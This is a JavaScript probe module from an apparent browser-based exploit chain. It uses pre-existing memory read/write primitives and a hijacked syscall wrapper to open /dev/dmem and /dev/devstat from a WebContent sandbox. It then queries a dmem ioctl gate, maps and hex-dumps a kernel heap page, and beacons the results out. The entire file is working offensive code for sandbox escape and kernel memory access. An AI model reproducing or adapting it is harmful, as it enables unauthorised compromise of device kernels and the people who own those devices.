// probe215 — dmem device gate + devstat kernel-heap export.
//
//   round 0: open /dev/dmem0, /dev/dmem1, /dev/dmem2 (O_RDWR), /dev/devstat (O_RDONLY)
//   round 1: ioctl(dmem0, 0x4008800a, &out8)         (DMEM query, read-only gate)
//            mmap(0, 0x4000, PROT_READ, MAP_SHARED, devstat, 0)
//
// If the dmem open succeeds and the query returns 0, the 20+ command dmem
// ioctl surface is usable (the gate is denyA/denyB + container match, not the
// 0x80811260 WebContent deny-list).  The devstat mmap exports a kernel heap
// page read-only.
const p215_SYS_OPEN = 5;
const p215_SYS_IOCTL = 54;
const p215_SYS_MMAP = 477;
const p215_O_RDONLY = 0;
const p215_O_RDWR = 2;
const p215_PROT_READ = 1;
const p215_MAP_SHARED = 1;

globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;

let p215_dmem0 = 0;
let p215_dmem1 = 0;
let p215_dmem2 = 0;
let p215_devstat = 0;
let p215_out8 = 0;

function p215_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p215_prev(index) {
  const prev = globalThis.POC_PREV;
  if (!prev || prev[index] === null || prev[index] === undefined) return null;
  const signed = BigInt.asIntN(64, prev[index]);
  if (signed < 0n || signed > BigInt(Number.MAX_SAFE_INTEGER)) return -1;
  return Number(signed);
}

function p215_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}

function poc_prepare() {
  p215_dmem0 = p215_str('/dev/dmem0');
  p215_dmem1 = p215_str('/dev/dmem1');
  p215_dmem2 = p215_str('/dev/dmem2');
  p215_devstat = p215_str('/dev/devstat');
  p215_out8 = malloc(0x10);
  write64(p215_out8, 0);
  write64(p215_out8 + 8, 0);
  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [
      { rax: p215_SYS_OPEN, address: T.syscall_wrapper, args: [p215_dmem0, p215_O_RDWR], tag: 'open_dmem0' },
      { rax: p215_SYS_OPEN, address: T.syscall_wrapper, args: [p215_dmem1, p215_O_RDWR], tag: 'open_dmem1' },
      { rax: p215_SYS_OPEN, address: T.syscall_wrapper, args: [p215_dmem2, p215_O_RDWR], tag: 'open_dmem2' },
      { rax: p215_SYS_OPEN, address: T.syscall_wrapper, args: [p215_devstat, p215_O_RDONLY], tag: 'open_devstat' },
    ];
  }

  const dmem0 = p215_prev(1);
  const devstat = p215_prev(4);
  beacon(
    'P215_OPEN',
    `dmem0=${dmem0}|dmem1=${p215_prev(2)}|dmem2=${p215_prev(3)}|devstat=${devstat}`,
  );
  // Always emit both so the result indices stay stable (a failed fd just
  // returns -1).
  return [
    { rax: p215_SYS_IOCTL, address: T.syscall_wrapper, args: [dmem0 === null ? -1 : dmem0, 0x4008800a, p215_out8], tag: 'dmem_query' },
    { rax: p215_SYS_MMAP, address: T.syscall_wrapper, args: [0, 0x4000, p215_PROT_READ, p215_MAP_SHARED, devstat === null ? -1 : devstat, 0], tag: 'mmap_devstat' },
  ];
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 2;
}

function poc_finish() {
  const query = p215_prev(1);
  const addr = p215_prev(2);
  let dump = 'n/a';
  if (addr !== null && addr > 0 && addr < 0x800000000000) {
    try {
      const bytes = read_memory(addr, 0x20, 'DEVSTAT_DUMP');
      dump = hex_bytes(bytes);
    } catch (e) {
      dump = 'read=err';
    }
  }
  beacon(
    'P215',
    `dmem_query=${query === null ? 'null' : query}|out8=0x${p215_u64(p215_out8).toString(16)}|devstat_addr=${addr === null ? 'null' : '0x' + addr.toString(16)}|dump=${dump}`,
  );
}
